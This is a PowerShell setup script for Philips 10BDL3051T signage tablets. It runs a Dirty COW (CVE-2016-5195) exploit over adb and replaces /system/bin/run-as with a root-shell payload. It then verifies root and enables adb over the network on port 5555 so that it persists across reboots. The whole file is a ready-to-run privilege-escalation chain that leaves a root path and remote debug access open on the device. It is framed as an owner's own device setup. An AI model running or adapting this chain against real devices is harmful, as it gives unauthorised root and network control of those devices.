# One-shot first-time setup for a Philips 10BDL3051T signage tablet (RK3188, Android 4.4.4,
# kernel 3.0.36): roots it via CVE-2016-5195 (Dirty COW) and makes `adb connect <ip>:5555`
# work after every reboot from now on. Just plug the tablet in over USB and run this script -
# no arguments needed, it auto-detects the device.
#
# Why this is needed on this specific device: /system is read-only and this vendor's kernel
# predates the Dirty COW fix (built Nov 2016). The exploit overwrites /system/bin/run-as (only
# otherwise used for `adb shell run-as`) so running it drops to a root shell instead. That patch
# lives in page cache, not on the actual block device, so it does NOT survive a reboot/reflash -
# just re-run this whole script again if root stops working. persist.adb.tcp.port, by contrast,
# is a real persisted system property and survives reboots fine on its own once set.
#
# Run it once per tablet (per flash). Got several tablets? Plug in one at a time and re-run.

param(
    [string]$AdbPath = "C:\Users\Kacper\Desktop\scrcpy-win64-v5.0\adb.exe",
    [string]$Serial = ""
)

$ErrorActionPreference = "Continue"
$here = Split-Path -Parent $MyInvocation.MyCommand.Path

function Invoke-Adb {
    param([string[]]$Cmd)
    if ($Serial) { & $AdbPath -s $Serial @Cmd }
    else { & $AdbPath @Cmd }
}

function Invoke-AdbShellStdin {
    param([string]$StdinText, [string[]]$Cmd)
    if ($Serial) { $StdinText | & $AdbPath -s $Serial @Cmd }
    else { $StdinText | & $AdbPath @Cmd }
}

Write-Host "=== Philips 10BDL3051T one-time root + network-adb setup ===" -ForegroundColor Cyan

Write-Host "`n[1/5] Looking for a connected device..."
$deviceLines = (Invoke-Adb @("devices")) | Select-String "\tdevice$"
if ($deviceLines.Count -eq 0) {
    throw "No device found over USB. Plug the tablet in (enable USB debugging if needed) and re-run this script."
}
$serials = @($deviceLines | ForEach-Object { ($_ -split "\t")[0] })
if ($serials.Count -gt 1 -and -not $Serial) {
    # Prefer a plain USB serial over a network (ip:port) entry - usually the same physical
    # device already reached once over adb tcpip, not actually a second tablet.
    $usbSerials = @($serials | Where-Object { $_ -notmatch ":" })
    if ($usbSerials.Count -eq 1) {
        $serials = @($usbSerials[0])
    } else {
        Write-Host "Multiple devices connected:" -ForegroundColor Yellow
        $serials | ForEach-Object { Write-Host "  $_" }
        throw "Re-run with -Serial <serial> to pick one, e.g.: .\root-tablet.ps1 -Serial AU1A1703004429"
    }
}
$foundSerial = $serials[0]
Write-Host "Using device: $foundSerial"

Write-Host "`n[2/5] Pushing the exploit..."
Invoke-Adb @("-s", $foundSerial, "push", "$here\dcow_exploit", "//data/local/tmp/dcow") | Out-Null
Invoke-Adb @("-s", $foundSerial, "push", "$here\run-as_payload", "//data/local/tmp/run-as") | Out-Null
Invoke-Adb @("-s", $foundSerial, "shell", "chmod 755 //data/local/tmp/dcow //data/local/tmp/run-as") | Out-Null

Write-Host "`n[3/5] Running Dirty COW against /system/bin/run-as..."
Write-Host "(takes up to ~100s and exits on its own - do not unplug or interrupt it)"
& $AdbPath -s $foundSerial shell "//data/local/tmp/dcow //data/local/tmp/run-as //system/bin/run-as ; sync"

Write-Host "`n[4/5] Verifying root..."
$idOutput = (Invoke-AdbShellStdin "id`nexit`n" @("-s", $foundSerial, "shell", "//system/bin/run-as")) -join "`n"
Write-Host $idOutput
if ($idOutput -notmatch "uid=0") {
    throw "Root check failed (no uid=0 above). Try running this script again; if it keeps failing, this tablet's firmware may already have the Dirty COW fix."
}
Write-Host "Root OK." -ForegroundColor Green

Write-Host "`n[5/5] Enabling adb-over-network on port 5555 (persists across reboots)..."
Invoke-AdbShellStdin "setprop persist.adb.tcp.port 5555`nsetprop ctl.restart adbd`nexit`n" @("-s", $foundSerial, "shell", "//system/bin/run-as") | Out-Null

Write-Host "Waiting for adbd to restart..."
$reconnected = $false
for ($i = 0; $i -lt 10; $i++) {
    Start-Sleep -Seconds 2
    & $AdbPath -s $foundSerial shell "echo ok" | Out-Null
    if ($LASTEXITCODE -eq 0) { $reconnected = $true; break }
}
if (-not $reconnected) {
    Write-Host "adbd didn't come back over USB in time - persist.adb.tcp.port is still set, just reconnect the USB cable or check the device." -ForegroundColor Yellow
}

$ip = $null
try {
    $ip = ((& $AdbPath -s $foundSerial shell "ip addr show eth0 2>/dev/null") -join "`n" | Select-String -Pattern "inet (\d+\.\d+\.\d+\.\d+)").Matches.Groups[1].Value
    if (-not $ip) {
        $ip = ((& $AdbPath -s $foundSerial shell "ip addr show wlan0 2>/dev/null") -join "`n" | Select-String -Pattern "inet (\d+\.\d+\.\d+\.\d+)").Matches.Groups[1].Value
    }
} catch {
    # best-effort only
}

Write-Host "`n=== Done ===" -ForegroundColor Cyan
if ($ip) {
    Write-Host "Tablet IP: $ip"
    Write-Host "From now on (including after reboots), connect over the network with:"
    Write-Host "  & `"$AdbPath`" connect ${ip}:5555"
} else {
    Write-Host "Could not auto-detect the tablet's IP - check Settings > Network on the device, then:"
    Write-Host "  & `"$AdbPath`" connect <tablet-ip>:5555"
}
Write-Host "`nGet a root shell any time with:"
Write-Host "  `"id`" | & `"$AdbPath`" -s $foundSerial shell //system/bin/run-as"
